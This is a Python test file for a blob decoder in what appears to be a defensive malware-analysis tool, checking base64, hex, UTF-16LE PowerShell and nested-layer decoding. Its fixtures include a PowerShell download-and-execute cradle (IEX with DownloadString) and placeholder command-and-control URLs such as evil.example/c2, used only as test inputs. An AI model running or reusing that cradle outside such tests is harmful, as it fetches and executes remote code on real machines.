"""Tests for the dependency-free blob decoder (analyzers.decode_blob).

The load-bearing cases: UTF-16LE PowerShell -EncodedCommand rendering (a plain
base64+UTF-8 path mangles it into null junk) and nested-layer detection.
"""
from __future__ import annotations

import base64

from verdict_api.analyzers import decode_blob


def test_plain_base64_utf8_text():
    blob = base64.b64encode(b"http://evil.example/c2").decode()
    r = decode_blob.decode(blob)
    assert r.ok
    assert r.encoding_used == "base64"
    assert r.text_charset == "utf-8"
    assert "evil.example" in r.text
    assert r.looks_binary is False


def test_powershell_encodedcommand_utf16le():
    # PowerShell -EncodedCommand is UTF-16LE base64. The decoder must render it
    # as text, not null-riddled junk.
    cmd = "IEX (New-Object Net.WebClient).DownloadString('http://x')"
    blob = base64.b64encode(cmd.encode("utf-16-le")).decode()
    r = decode_blob.decode(blob)
    assert r.ok
    assert r.text_charset == "utf-16le"
    assert "DownloadString" in r.text
    assert "\x00" not in r.text  # not mangled


def test_hex_decoding():
    blob = b"powershell -nop".hex()
    r = decode_blob.decode(blob, encoding="hex")
    assert r.ok
    assert r.encoding_used == "hex"
    assert "powershell" in r.text


def test_auto_prefers_printable_result():
    # A string that is valid hex AND valid base64 length-wise: auto picks the
    # decoding that yields printable text.
    blob = base64.b64encode(b"cleartext payload here").decode()
    r = decode_blob.decode(blob, encoding="auto")
    assert r.ok
    assert "cleartext payload" in r.text


def test_nested_layer_is_flagged():
    inner = base64.b64encode(b"http://stage2.example/payload").decode()
    outer = base64.b64encode(inner.encode()).decode()
    r = decode_blob.decode(outer)
    assert r.ok
    assert r.nested_hint
    assert "decode_blob again" in r.nested_hint


def test_binary_result_gets_hex_and_strings_preview():
    raw = b"MZ\x90\x00\x03" + b"\x00" * 8 + b"thisisastring" + b"\xff\xfe\x01\x02"
    blob = base64.b64encode(raw).decode()
    r = decode_blob.decode(blob)
    assert r.ok
    assert r.looks_binary is True
    assert "first-bytes(hex)" in r.text
    assert "thisisastring" in r.text


def test_non_encoded_input_fails_cleanly():
    r = decode_blob.decode("this is just a sentence, not encoded")
    assert r.ok is False
    assert "no plausible" in r.note


def test_empty_and_bad_encoding():
    assert decode_blob.decode("").ok is False
    assert decode_blob.decode("   ").ok is False
    bad = decode_blob.decode("aGVsbG8=", encoding="rot13")
    assert bad.ok is False
    assert "unsupported encoding" in bad.note


def test_format_for_prompt_surfaces_text_and_nested():
    inner = base64.b64encode(b"http://stage2.example/x").decode()
    outer = base64.b64encode(inner.encode()).decode()
    out = decode_blob.format_for_prompt(decode_blob.decode(outer))
    assert "decoded as base64" in out
    assert "NESTED" in out


def test_format_for_prompt_failure():
    # Contains a comma — not a valid base64/hex charset, so decoding fails and
    # format surfaces the explanatory note rather than a bogus decode.
    out = decode_blob.format_for_prompt(decode_blob.decode("not, encoded, at all"))
    assert out.startswith("decode_blob:")


def test_never_raises_on_garbage():
    for junk in (b"\x00\xff" * 500, b"/#" * 1000, b"====", b"abc"):
        decode_blob.decode(junk.decode("latin-1"))
    # Oversized input is truncated, not rejected with an exception.
    decode_blob.decode("A" * 200_000)
